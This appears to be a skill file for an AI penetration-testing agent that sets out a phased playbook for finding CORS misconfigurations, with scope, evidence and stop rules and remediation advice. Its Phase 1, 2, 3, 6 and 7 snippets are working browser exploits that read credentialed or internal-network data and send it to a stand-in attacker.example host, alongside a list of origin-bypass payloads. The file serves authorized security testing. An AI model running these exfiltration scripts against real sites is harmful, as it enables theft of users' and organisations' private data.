---
id: cors
name: CORS
description: "Cross-origin resource sharing misconfiguration: reflected origins, null origin, credentialed reads, lookalike/regex bypasses, Vary: Origin cache poisoning, internal-network CORS, subdomain XSS chains and JSONP comparison."
aliases: [cors, cross-origin, cross-origin-resource-sharing]
triggers: [cors, access control allow origin, cross origin, preflight, null origin, origin reflection, vary origin, jsonp, credentialed cors]
route: client
---

# CORS

<!-- Authority: AGENTS.md > prioritization.md > this skill. Do not weaken scope, evidence or FP gates. -->
<!-- Tool watchdog applies: any origin fuzzer / preflight scanner > 5 minutes triggers the check below. -->
<!-- OOB uses only the user-provided Collaborator/Interactsh domain. Never self-trigger. -->
<!-- Stop at first proof: cross-origin read of sensitive data, not just header reflection. -->
<!-- Do not register/point a real malicious domain at lookalike bypasses; use placeholders. -->

## When to use

The application exposes an API that a browser can call cross-origin and browser
credentials or sensitive responses are involved. Also when:

- `Access-Control-Allow-Origin`, `Access-Control-Allow-Credentials`, or preflight
  headers appear in any response.
- A JSON API is "protected" from CSRF but might be readable cross-origin.
- A subdomain-scoped cookie set exists (`*.target.com`).
- An internal-only API is reachable from a user's browser.
- A JSONP endpoint (`?callback=`) exists.

## Preconditions

- Scope confirmed by `runtime_preflight.py` with explicit `--scope` patterns.
- Two accounts you control (A and B), ideally in different tenants.
- Baseline request/response for each endpoint (raw, timestamped).
- A local attacker page under your control (localhost lab is fine).
- Stop condition written: first cross-origin read of a sensitive field, then stop.
- Tool watchdog armed (see below).

## Tool watchdog (mandatory rule)

Any command running **more than 5 minutes** triggers:

1. Is it producing output? Inspect log, stdout,
   `ps -o pid,etime,pcpu,pmem,cmd -p <pid>`, `lsof -p <pid>`.
2. Is it stuck? No new lines in 60s, CPU ~0%, network idle.
3. **Ask the user before killing.** Report: elapsed, last output line, suspected
   cause, exact kill command.
4. On approval: `SIGTERM`, wait 10s, then `SIGKILL`.
5. Record in `notes/session-bootstrap.md`: tool, start UTC, kill UTC, reason,
   evidence path.

Applies to origin fuzzers, preflight scanners, JSONP enumeration, batch origin
tests.

## Phase 0 — Surface map

- [ ] Find endpoints that return **sensitive data** (profile, orders, tokens,
      tenant data).
- [ ] Note every endpoint that returns ACAO / ACAC / Vary.
- [ ] Note which endpoints accept cookies (credentialed) vs bearer-only.
- [ ] Note subdomains and their cookie scopes (`*.target.com`).
- [ ] Note JSONP endpoints (`?callback=`, `?jsonp=`, `?cb=`).
- [ ] Note any internal-only APIs reachable from the browser.

## Phase 1 — Core attack

1. [ ] Pick an endpoint that returns sensitive data.
2. [ ] Send the request with `Origin: https://attacker.example` (a domain you own).
3. [ ] Check `Access-Control-Allow-Origin` — is it the attacker origin?
4. [ ] Check `Access-Control-Allow-Credentials: true`.
5. [ ] If both → browser fetch PoC on your attacker page:

```html
<script>
fetch('https://target.com/api/profile', { credentials: 'include' })
  .then(r => r.json())
  .then(d => fetch('https://attacker.example/log?d=' + btoa(JSON.stringify(d))));
</script>
```

- [ ] Verify from a logged-in browser: the victim's data is read cross-origin.

Header reflection alone is not a finding. Proof = a browser reading a sensitive
field from a credentialed response.

## Phase 2 — Null origin

### How `Origin: null` is produced

| Context | Origin |
| --- | --- |
| `<iframe sandbox>` (no `allow-same-origin`) | `null` |
| `data:` URI | `null` |
| `file:` protocol (local HTML) | `null` |
| Some cross-origin redirect chains | `null` |
| `blob:` from an opaque origin | `null` |

### Exploit

```html
<iframe sandbox="allow-scripts allow-forms" srcdoc="
<script>
fetch('https://target.com/api/user/profile', {credentials:'include'})
  .then(r=>r.json())
  .then(d=>fetch('https://attacker.example/log?d='+btoa(JSON.stringify(d))));
</script>
"></iframe>
```

- [ ] Send `Origin: null` first; if accepted, build the sandbox PoC.
- [ ] Confirm the server sends `ACAO: null` and `ACAC: true`.
- [ ] Confirm data is readable.

## Phase 3 — Subdomain / XSS chain

### Flow

- [ ] API at `api.target.com` allows CORS from `*.target.com`.
- [ ] Find XSS on any subdomain (`blog.target.com`, `dev.target.com`).
- [ ] From the XSS context, make credentialed requests to `api.target.com`.
- [ ] CORS allows the read → attacker reads sensitive API responses.

### PoC (injected via XSS on a subdomain)

```js
fetch('https://api.target.com/v1/user/profile', { credentials: 'include' })
  .then(r => r.json())
  .then(d => navigator.sendBeacon('https://attacker.example/exfil', JSON.stringify(d)));
```

### Why it works

- `blog.target.com` is same-site with `api.target.com` → SameSite cookies sent.
- CORS allowlist includes `*.target.com` → `ACAO: https://blog.target.com`.
- Combined: SameSite bypass + CORS read.

### Recon for this chain

- [ ] Enumerate subdomains (amass, subfinder, crt.sh).
- [ ] Test each for XSS (stored, reflected, DOM).
- [ ] Check if API CORS accepts subdomain origins.
- [ ] Subdomain-takeover candidates also qualify.

## Phase 4 — Lookalike / regex bypass

### Common flawed patterns

| Intended pattern | Flaw | Bypass origin |
| --- | --- | --- |
| `^https?://.*\.target\.com$` | `.*` matches anything | `https://attacker-target.com` |
| `^https?://.*target\.com$` | Missing anchor | `https://nottarget.com`, `https://attacker.com/.target.com` |
| `target\.com` (substring) | No anchors | `https://attacker.com?target.com` |
| `^https?://(.*\.)?target\.com$` | Missing port restriction | `https://target.com.attacker.com:443` |
| `^https://[a-z]+\.target\.com$` | Missing end anchor | misses `-`, digits |

### Test payloads

```text
https://attacker.com/.target.com
https://target.com.attacker.com
https://attackertarget.com
https://target.com%60attacker.com
https://target.com%2F@attacker.com
https://attacker.com#.target.com
https://attacker.com?.target.com
null
```

### Prefix / suffix matching (checklist)

- [ ] If `example.com` is the target, try `ay7aga-example.com`.
- [ ] Try `ay7agaexample.com`.
- [ ] Try `example.com.attacker.com`.
- [ ] Try `attackerexample.com`.
- [ ] Do not register/point a real malicious domain; use placeholders.

### Unicode normalization

- [ ] `https://target.com` vs `https://ⓣarget.com` — compare server normalization.
- [ ] Only on your own attacker origin.

## Phase 5 — Vary: Origin cache poisoning

### Problem

When the server reflects `Origin` in `ACAO` but does not include `Vary: Origin`,
intermediary caches (CDN, reverse proxy) may serve the same cached response to
different origins:

- Attacker requests `Origin: https://attacker.example` → response cached with
  `ACAO: https://attacker.example`.
- Victim requests the same URL (no `Origin` or different) → cache serves the
  attacker's `ACAO`.
- Victim's browser allows `attacker.example` to read the response.

### Detection

```bash
curl -H "Origin: https://evil.example" https://target.com/api/data -I
curl -H "Origin: https://target.com"     https://target.com/api/data -I
# Compare: if both responses have ACAO: https://evil.example → cache poisoned.
```

### Exploitation

- [ ] Warm the cache with `Origin: https://attacker.example`.
- [ ] Victim visits the same URL.
- [ ] Cached `ACAO: https://attacker.example` allows attacker to read the response.
- [ ] Attacker page fetches the URL → reads cached response with credentials.

### Fix verification (for the report)

- [ ] Response includes `Vary: Origin`.
- [ ] Cache key includes the `Origin` header.
- [ ] Alternatively `ACAO` is not reflected (hardcoded allowlist).

## Phase 6 — Internal-network CORS

### Scenario

Internal-only API (e.g., `http://192.168.1.100:8080/admin`) with `ACAO: *`.

### Attack chain

- [ ] Attacker sends a victim (internal employee) a link to `attacker.example`.
- [ ] Attacker JS fetches internal API:

```js
const internalAPIs = [
  'http://192.168.1.1/admin/config',
  'http://10.0.0.1:8080/api/users',
  'http://172.16.0.1:9200/_cat/indices',   // Elasticsearch
  'http://localhost:8500/v1/agent/members', // Consul
];
internalAPIs.forEach(url => {
  fetch(url)
    .then(r => r.text())
    .then(d => navigator.sendBeacon('https://attacker.example/exfil', JSON.stringify({url, d})))
    .catch(() => {});
});
```

- [ ] CORS `*` → response readable → exfiltrate internal data.

### Port scanning via CORS timing

- [ ] Port open: connection established → CORS error timing differs.
- [ ] Port closed: connection refused → fast error.
- [ ] Host down: timeout → slow error.

### Combined with DNS rebinding

- [ ] Attacker domain with short TTL.
- [ ] First resolution → attacker IP (serves malicious JS).
- [ ] Second resolution → internal IP.
- [ ] JS fetches `attacker.example/admin` → hits internal server.
- [ ] Same-origin satisfied → response readable.
- [ ] Use only with the provided DNS rebinding service; no self-trigger.

## Phase 7 — JSONP (comparison, not primary)

### Mechanism

```html
<script>
function stolen(data) {
  fetch('https://attacker.example/collect', { method: 'POST', body: JSON.stringify(data) });
}
</script>
<script src="https://target.com/api/userinfo?callback=stolen"></script>
```

- [ ] Victim's browser sends cookies → authenticated response →
      `stolen({"name":"victim",...})`.

### When to try

- [ ] Only if a JSONP endpoint exists (`?callback=`, `?jsonp=`, `?cb=`).
- [ ] Only if the response contains sensitive data.
- [ ] Confirm there is no Referer/Origin check on the JSONP endpoint.

### CORS vs JSONP

| Aspect | JSONP | CORS |
| --- | --- | --- |
| Mechanism | `<script>` tag, callback | `ACAO` header |
| Methods | GET only | Any (preflight for non-simple) |
| Data | Wrapped | Native JSON |
| Errors | None | Yes |
| Control | Referer/callback | Origin + allowlist |
| Credentials | Always | Only with `include` + server allow |

If CORS is properly configured, JSONP is not needed. If JSONP exists, it often
indicates legacy code and is worth one test.

## Phase 8 — Preflight and methods

- [ ] `OPTIONS` preflight: does the server trust `Access-Control-Request-Method`?
- [ ] `Access-Control-Allow-Methods: *` or overbroad (PUT, DELETE) — check.
- [ ] `Access-Control-Allow-Headers: *` or overbroad.
- [ ] `Access-Control-Max-Age` long enough to cache a poisoned preflight.
- [ ] Cached preflight: change the method after a preflight was cached.
- [ ] `Access-Control-Expose-Headers`: does it expose sensitive headers?

## Phase 9 — Browser PoC hygiene

- [ ] Host the PoC on your controlled domain (or localhost lab).
- [ ] Log to your domain (Collaborator/Intercept). Do not log to a third-party.
- [ ] Capture: request, response headers, response body (redacted), victim context.
- [ ] Confirm the read happened in the victim's browser, not in a server-side fetch.

### Dual-site lab pattern

- Server A (target): `localhost:8981` — login, authenticated API.
- Server B (attacker): `localhost:8982` — attack page.
- Victim logs into A → gets session cookie → visits B → B's page fetches A.

## High-value signals

- Reflected origin or `null` with `ACAC: true` on a sensitive endpoint.
- Wildcard origin combined with credentials or token-bearing responses.
- Cross-origin read of another user's or tenant's data.
- Subdomain allowlist + XSS on any subdomain → full API read.
- Lookalike/regex bypass reflected in `ACAO`.
- `Vary: Origin` missing → cache poisoning.
- Internal API with `ACAO: *` reachable from an employee's browser.
- JSONP endpoint returning sensitive data without Referer check.

## Evidence

- Request with a controlled `Origin`, full response headers and body (redacted).
- Browser fetch PoC under `evidence/` reading a sensitive field.
- Victim session context and the data class exposed.
- For cache poisoning: two `curl -I` outputs showing the same `ACAO`.
- For subdomain chain: XSS PoC + CORS read from that subdomain.
- For internal CORS: internal URL, response snippet (redacted), victim context.
- One-sentence impact statement and stop point.
- Redact cookies, tokens, PII, customer data; keep raw locally.

## False positives

- `ACAO: *` without credentials and only public data.
- Reflected origin without `ACAC: true` on an unauthenticated endpoint.
- Headers present but the response contains no sensitive data.
- Browser blocks the response due to a missing preflight or cookie policy.
- Origin reflected but the request is rejected server-side (403/401).
- `ACAO` on a `Cache-Control: no-store` endpoint (no cache poisoning).
- JSONP endpoint that requires a Referer allowlist and enforces it.
- Internal CORS `*` on an endpoint that requires a network-level auth you don't have.
- Lookalike origin accepted but response contains no data.

## Learning engine hooks (optional, recommended)

`during_testing` signals: `cors_reflected_origin`, `cors_null_origin`,
`cors_credentials_true`, `cors_subdomain_allowlist`, `cors_regex_bypass`,
`cors_vary_missing`, `cors_internal_wildcard`, `jsonp_endpoint`,
`jsonp_no_referer_check`, `browser_read_confirmed`.

`after_finding` severity calibrated by `prioritization.md`; non-confirmed capped
at P2.

## Promotion & FP gate

- Never promote past OBSERVATION without reproducing twice from a clean session.
- Apply the ten-question FP gate in `prioritization.md` §17.3 before any report.
- Stop at the first proof of cross-origin read of a sensitive field.
- Header reflection alone is not a finding.
- No registering/pointing a real malicious domain at lookalike bypasses.
- Internal CORS tests only against your own environment.
- DNS rebinding only via the user-provided service; no self-trigger.

## Reporting

Name the endpoint, the reflected origin, the credentials mode and the data
exposed. Include the raw request with `Origin`, the full response headers, and
the browser PoC output. Recommend a strict origin allowlist (exact match),
`Vary: Origin`, no wildcard with credentials, and removing JSONP endpoints.
